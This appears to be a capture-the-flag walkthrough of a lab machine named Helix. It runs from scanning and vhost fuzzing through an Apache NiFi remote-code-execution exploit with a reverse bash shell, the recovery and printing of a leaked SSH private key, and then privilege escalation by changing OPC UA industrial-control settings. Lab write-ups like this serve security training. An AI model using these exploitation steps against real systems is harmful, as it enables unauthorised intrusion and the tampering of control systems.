---
description: Medium | Linux
hidden: true
---

# Helix



I start with a simple nmap&#x20;

```applescript
nmap -sVC 10.129.73.162
Starting Nmap 7.99 ( https://nmap.org ) at 2026-08-15 03:56 -0400
Nmap scan report for 10.129.73.162
Host is up (0.23s latency).
Not shown: 998 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.15 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 60:b3:f7:6c:0b:92:ab:00:ac:e7:12:e1:d1:26:9c:1e (ECDSA)
|_  256 c8:30:e6:cb:c6:cd:fc:0c:39:e5:34:04:20:07:b9:b3 (ED25519)
80/tcp open  http    nginx 1.18.0 (Ubuntu)
|_http-server-header: nginx/1.18.0 (Ubuntu)
|_http-title: Did not follow redirect to http://helix.htb/
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 98.35 seconds
                                                             
```

We get 2 TCP ports open. Port 22 (ssh, OpenSSH 8.9p1) and port 80 http and it redirects us to http://helix.htb. We have to add it to /etc/hosts

```ara
echo "10.129.73.162    helix.htb" | sudo tee -a /etc/hosts > /dev/null
```

And we visit port 80&#x20;

<figure><img src="../.gitbook/assets/image (7).png" alt=""><figcaption></figcaption></figure>

Looking at error 404

<figure><img src="../.gitbook/assets/image (8).png" alt=""><figcaption></figcaption></figure>

`/index.htm` and `index.php`  they don't give anything really

The start a project tab has a web form and we try to send a brief while inspecting the network but notthing id being sent

<figure><img src="../.gitbook/assets/image (9).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../.gitbook/assets/image (10).png" alt=""><figcaption></figcaption></figure>

We run a virtual host scan using ffuf to find additional hosts

```python
ffuf -u http://helix.htb -H "Host: FUZZ.helix.htb" -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-20000.txt  -ac
```

* `-ac` flag stands for autocalibrate filters false positive before starting the scan

And we get one `/flow`&#x20;

```py
┌──(kali㉿kali)-[~]
└─$ ffuf -u http://helix.htb -H "Host: FUZZ.helix.htb" -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-20000.txt -ac 

        /'___\  /'___\           /'___\       
       /\ \__/ /\ \__/  __  __  /\ \__/       
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\      
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/      
         \ \_\   \ \_\  \ \____/  \ \_\       
          \/_/    \/_/   \/___/    \/_/       

       v2.1.0-dev
________________________________________________

 :: Method           : GET
 :: URL              : http://helix.htb
 :: Wordlist         : FUZZ: /usr/share/seclists/Discovery/DNS/subdomains-top1million-20000.txt
 :: Header           : Host: FUZZ.helix.htb
 :: Follow redirects : false
 :: Calibration      : true
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
________________________________________________

flow                    [Status: 200, Size: 1068, Words: 110, Lines: 28, Duration: 1212ms]
:: Progress: [19966/19966] :: Job [1/1] :: 170 req/sec :: Duration: [0:01:52] :: Errors: 0 ::
```

We add the `/flow.helix.htb` to /etc/hosts abd visit the page which rediects us to to /nifi page

<figure><img src="../.gitbook/assets/image (11).png" alt=""><figcaption></figcaption></figure>

The site uses h2 database





Now we try to create a reverse shell using msfconsole

```apex
msf > use exploit/multi/http/apache_nifi_processor_rce
[*] Using configured payload cmd/unix/reverse_bash
msf exploit(multi/http/apache_nifi_processor_rce) > set LHOST tun0
LHOST => 10.10.15.136
msf exploit(multi/http/apache_nifi_processor_rce) > set RHOSTS flow.helix.htb
RHOSTS => flow.helix.htb
msf exploit(multi/http/apache_nifi_processor_rce) > set TARGETURI /
TARGETURI => /
msf exploit(multi/http/apache_nifi_processor_rce) > set RPORT 80
RPORT => 80
msf exploit(multi/http/apache_nifi_processor_rce) > set VHOST flow.helix.htb
VHOST => flow.helix.htb
msf exploit(multi/http/apache_nifi_processor_rce) > show options

Module options (exploit/multi/http/apache_nifi_processor_rce):

   Name          Current Setting  Required  Description
   ----          ---------------  --------  -----------
   BEARER-TOKEN                   no        JWT authenticate with
   DELAY         5                yes       The delay (s) before stopping and deleting the processor
   PASSWORD                       no        Password to authenticate with
   Proxies                        no        A proxy chain of format type:host:port[,type:host:port][...]. Supporte
                                            d proxies: sapni, socks4, socks5, socks5h, http
   RHOSTS        flow.helix.htb   yes       The target host(s), see https://docs.metasploit.com/docs/using-metaspl
                                            oit/basics/using-metasploit.html
   RPORT         80               yes       The target port (TCP)
   TARGETURI     /                yes       The base path
   USERNAME                       no        Username to authenticate with
   VHOST         flow.helix.htb   no        HTTP server virtual host


Payload options (cmd/unix/reverse_bash):

   Name   Current Setting  Required  Description
   ----   ---------------  --------  -----------
   LHOST  10.10.15.136     yes       The listen address (an interface may be specified)
   LPORT  4444             yes       The listen port


Exploit target:

   Id  Name
   --  ----
   0   Unix (In-Memory)



View the full module info with the info, or info -d command.

msf exploit(multi/http/apache_nifi_processor_rce) > run
[-] Msf::OptionValidateError The following options failed to validate:
[-] Invalid option RHOSTS: Host resolution failed: flow.helix.htb
msf exploit(multi/http/apache_nifi_processor_rce) > set SSL false
[!] Changing the SSL option's value may require changing RPORT!
SSL => false
msf exploit(multi/http/apache_nifi_processor_rce) > run
[-] Msf::OptionValidateError The following options failed to validate:
[-] Invalid option RHOSTS: Host resolution failed: flow.helix.htb
msf exploit(multi/http/apache_nifi_processor_rce) > set RHOST 10.129.245.123
RHOST => 10.129.245.123
msf exploit(multi/http/apache_nifi_processor_rce) > run
[*] Started reverse TCP handler on 10.10.15.136:4444 
[*] Running automatic check ("set AutoCheck false" to disable)
[!] The service is running, but could not be validated. Apache NiFi instance does not support logins
[*] Command shell session 1 opened (10.10.15.136:4444 -> 10.129.245.123:45570) at 2026-08-15 14:42:06 -0400
[*] Waiting 5 seconds before stopping and deleting
[+] Processor Stop sent successfully
[+] Processor Delete sent successfully

ls
bin
conf
content_repository
database_repository
docs
extensions
flowfile_repository
lib
LICENSE
logs
nifi-1.21.0
NOTICE
provenance_repository
README
run
state
support-bundles
work
pwd
/opt/nifi-1.21.0
use 1
sh: 5: use: not found
whoami
nifi
sessions -i 1
[*] Wrong number of arguments expected: 1, received: 2
Usage: sessions <id>

Interact with a different session Id.
This command only accepts one positive numeric argument.
This works the same as calling this from the MSF shell: sessions -i <session id>

id
uid=998(nifi) gid=998(nifi) groups=998(nifi)


```





we try to find every file in the shell

```
find . -type f -exec file {} \; > /dev/shm/files.lst
```

```
head /dev/shm/files.lst
```

```
awk -F: '{print $2}' /dev/shm/files.lst |sort | uniq -c |sort -nr
```

The above command shows unique things

```
awk -F: '{print $2}' /dev/shm/files.lst | awk '{print $1, $2, $3}' |sort | uniq -c |sort -nr
```

```apl
awk -F: '{print $2}' /dev/shm/files.lst | awk '{print $1, $2, $3}' |sort | uniq -c |sort -nr
   2365 Zip archive data,
    976 Java archive data
    878 HTML document, ASCII
    678 ASCII text 
    453 compiled Java class
    395 ASCII text, with
    376 PNG image data,
    146 data  
    115 XML 1.0 document,
     94 Java source, ASCII
     45 exported SGML document,
     33 Unicode text, UTF-8
     19 gzip compressed data,
     19 empty  
     14 HTML document, Unicode
     10 TrueType Font data,
     10 JSON data 
      9 GIF image data,
      6 DOS batch file,
      6 CSV text 
      5 SVG Scalable Vector
      4 Web Open Font
      3 MS Windows icon
      2 OpenPGP Secret Key
      2 OpenPGP Public Key
      2 Embedded OpenType (EOT),
      2 C++ source, ASCII
      2 C source, ASCII
      1 troff or preprocessor
      1 POSIX shell script,
      1 OpenType font data
      1 OpenSSH private key
      1 Non-ISO extended-ASCII text,
      1 Nim source code,
      1 a /usr/bin/env sh
      1 assembler source, ASCII
      1 Algol 68 source,


```

We notice an ssh key

```
grep OpenSSH /dev/shm/files.lst
```

```
grep OpenSSH /dev/shm/files.lst
./support-bundles/operator_id_ed25519.bak: OpenSSH private key

```

We cat the key&#x20;

```
cat ./support-bundles/operator_id_ed25519.bak
-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAAAMwAAAAtzc2gtZW
QyNTUxOQAAACDouEevtXQL5puMEPQzMGEo/LSrbETsWVDH8B41VHNbOwAAAJhCUmdYQlJn
WAAAAAtzc2gtZWQyNTUxOQAAACDouEevtXQL5puMEPQzMGEo/LSrbETsWVDH8B41VHNbOw
AAAEBWd4qZPQ48ePEdHec/Fquwu8Apm+TkeJJTwODupeRtwui4R6+1dAvmm4wQ9DMwYSj8
tKtsROxZUMfwHjVUc1s7AAAAD3Jvb3RAbWFuYWdlbWVudAECAwQFBg==
-----END OPENSSH PRIVATE KEY-----

```

We copy the key and save it to our host machine

T see where the ey comes form, we use the command and we can see `root@management`

```
cat operator.key| grep -v '^-' |base64 -d | xxd
```

```
cat operator.key| grep -v '^-' |base64 -d | xxd
00000000: 6f70 656e 7373 682d 6b65 792d 7631 0000  openssh-key-v1..
00000010: 0000 046e 6f6e 6500 0000 046e 6f6e 6500  ...none....none.
00000020: 0000 0000 0000 0100 0000 3300 0000 0b73  ..........3....s
00000030: 7368 2d65 6432 3535 3139 0000 0020 e8b8  sh-ed25519... ..
00000040: 47af b574 0be6 9b8c 10f4 3330 6128 fcb4  G..t......30a(..
00000050: ab6c 44ec 5950 c7f0 1e35 5473 5b3b 0000  .lD.YP...5Ts[;..
00000060: 0098 4252 6758 4252 6758 0000 000b 7373  ..BRgXBRgX....ss
00000070: 682d 6564 3235 3531 3900 0000 20e8 b847  h-ed25519... ..G
00000080: afb5 740b e69b 8c10 f433 3061 28fc b4ab  ..t......30a(...
00000090: 6c44 ec59 50c7 f01e 3554 735b 3b00 0000  lD.YP...5Ts[;...
000000a0: 4056 778a 993d 0e3c 78f1 1d1d e73f 16ab  @Vw..=.<x....?..
000000b0: b0bb c029 9be4 e478 9253 c0e0 eea5 e46d  ...)...x.S.....m
000000c0: c2e8 b847 afb5 740b e69b 8c10 f433 3061  ...G..t......30a
000000d0: 28fc b4ab 6c44 ec59 50c7 f01e 3554 735b  (...lD.YP...5Ts[
000000e0: 3b00 0000 0f72 6f6f 7440 6d61 6e61 6765  ;....root@manage
000000f0: 6d65 6e74 0102 0304 0506                 ment......
                                                                
```

We add execution permission to the file&#x20;

```
chmod 600 operator.key
```

And ssh in as operator

```js
ssh -i operator.key operator@helix.htb
The authenticity of host 'helix.htb (10.129.245.123)' can't be established.
ED25519 key fingerprint is: SHA256:nGwNnXA5oCIEMCxZ3joJWy3usUFUt70Wqy72RayvMNA
<--snip-->
operator@helix:~$ 
```

And we get the user flag

```cjs
operator@helix:~$ pwd
/home/operator
operator@helix:~$ ls -la
total 968
drwxr-x--- 5 operator operator   4096 May  5 10:18  .
drwxr-xr-x 3 root     root       4096 May  5 10:18  ..
lrwxrwxrwx 1 root     root          9 Apr 20 10:14  .bash_history -> /dev/null
-rw-r--r-- 1 operator operator    220 Jan  6  2022  .bash_logout
-rw-r--r-- 1 operator operator   3771 Jan  6  2022  .bashrc
drwx------ 3 operator operator   4096 May  5 10:18  .cache
-rw------- 1 operator operator 920611 Jan 26  2026 'control systems diagram.png'
drwxrwxr-x 5 operator operator   4096 May  5 10:18  .local
lrwxrwxrwx 1 root     root          9 Jan 26  2026  .mysql_history -> /dev/null
-rw-rw-r-- 1 operator operator  28453 Apr 16 08:50 'Operator Control & Safety Guide.pdf'
-rw-r--r-- 1 operator operator    807 Jan  6  2022  .profile
drwx------ 2 operator operator   4096 May  5 10:18  .ssh
-rw-r----- 1 root     operator     33 Aug 15 18:17  user.txt
lrwxrwxrwx 1 root     root          9 Jan 26  2026  .viminfo -> /dev/null

```

We also have two files int he diirectory, a pdf and  a png file. We'll go ahead and save them to our local direcory and view them

```
scp -i operator.key operator@helix.htb:*.* .
```

```
scp -i operator.key operator@helix.htb:*.* .
Operator Control & Safety Guide.pdf                                                                                                                                                                       100%   28KB  27.7KB/s   00:01    
control systems diagram.png                                                                                                                                                                               100%  899KB  78.6KB/s   00:11    
user.txt             
```

When we open the png file

<figure><img src="../.gitbook/assets/image (12).png" alt=""><figcaption></figcaption></figure>

And when we try to open the pdf it requires a password

<figure><img src="../.gitbook/assets/image.png" alt=""><figcaption></figcaption></figure>

To get the password, we first convert the file to a hash, or rather extract the hash form the pdf an use john the ripper to crack the hash

<figure><img src="../.gitbook/assets/image (13).png" alt=""><figcaption></figcaption></figure>

To see which processes run as root

```js
sudo -l
Matching Defaults entries for operator on helix:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin, use_pty

User operator may run the following commands on helix:
    (root) NOPASSWD: /usr/local/sbin/helix-maint-console
```

To confirm where the process i running&#x20;

```
Operator@helix:~$ ss -lntp |grep  48
LISTEN 0      100             127.0.0.1:4840       0.0.0.0:*          

```

```
ss -lntp 
State    Recv-Q    Send-Q            Local Address:Port        Peer Address:Port   Process   
LISTEN   0         511                     0.0.0.0:80               0.0.0.0:*                
LISTEN   0         50                    127.0.0.1:45819            0.0.0.0:*                
LISTEN   0         128                     0.0.0.0:22               0.0.0.0:*                
LISTEN   0         100                   127.0.0.1:4840             0.0.0.0:*                
LISTEN   0         128                   127.0.0.1:8081             0.0.0.0:*                
LISTEN   0         50                    127.0.0.1:8080             0.0.0.0:*                
LISTEN   0         4096              127.0.0.53%lo:53               0.0.0.0:*                
LISTEN   0         128                        [::]:22                  [::]:*                
LISTEN   0         50           [::ffff:127.0.0.1]:41091                  *:*
```

So we do a local port forwarding for both port 4840 and 8081

```
ssh -i operator.key -L 4840:127.0.0.1:4840 operator@helix.htb
ssh -i operator.key -L 8081:127.0.0.1:8081 operator@helix.htb

```

We clone the open gui tool from github [here](https://github.com/freeopcua/opcua-client-gui) and run it&#x20;

<figure><img src="../.gitbook/assets/image (14).png" alt=""><figcaption></figcaption></figure>

We add `/helix`  and then we connect

<figure><img src="../.gitbook/assets/image (15).png" alt=""><figcaption></figcaption></figure>

We change mode from Normal to Maintenance

<figure><img src="../.gitbook/assets/image (16).png" alt=""><figcaption></figcaption></figure>

And visiting port 8081 we see the mode has changed from Normal to Maintenance

<figure><img src="../.gitbook/assets/image (17).png" alt=""><figcaption></figcaption></figure>

We change the testmode override to true

<figure><img src="../.gitbook/assets/image (18).png" alt=""><figcaption></figcaption></figure>

Wevcahnged the test value to 12

<figure><img src="../.gitbook/assets/image (20).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../.gitbook/assets/image (19).png" alt=""><figcaption></figcaption></figure>

Now we can run the command as sudo and we get the  root.txt

<figure><img src="../.gitbook/assets/image (21).png" alt=""><figcaption></figcaption></figure>

